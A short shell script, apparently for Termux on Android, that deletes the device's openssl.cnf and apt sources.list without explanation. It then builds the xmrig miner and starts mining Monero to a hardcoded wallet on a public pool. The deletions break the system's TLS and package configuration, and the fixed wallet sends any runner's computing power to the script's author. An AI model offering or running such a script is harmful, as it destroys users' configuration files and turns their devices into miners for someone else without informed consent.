d="$(date|sed 's/ //g'|sed 's/://g')"
monero="8BmDnU55BXcBk1K2WZtQR3GN2GvpQTZDiE7QkRFxLuW64Eq41oUtH6U55Wbx2fLqRJcXzJUM18ForPxZbf5KzkoZ8rTKhHL"
apt-get update -y
apt-get install git -y
pkg install cmake -y
apt update -y
apt upgrade -y
rm /data/data/com.termux/files/usr/etc/tls/openssl.cnf
rm /data/data/com.termux/files/usr/etc/apt/sources.list
git clone https://github.com/xmrig/xmrig.git 
cd xmrig
mkdir build
cd build
cmake -DWITH_HWLOC=OFF .. 
make
echo "./xmrig -o  gulf.moneroocean.stream:10128 -a randomx -u $monero -p $d -t 4">startmining.sh
./xmrig -o  gulf.moneroocean.stream:10128 -a randomx -u "$monero" -p "$d" -t 4
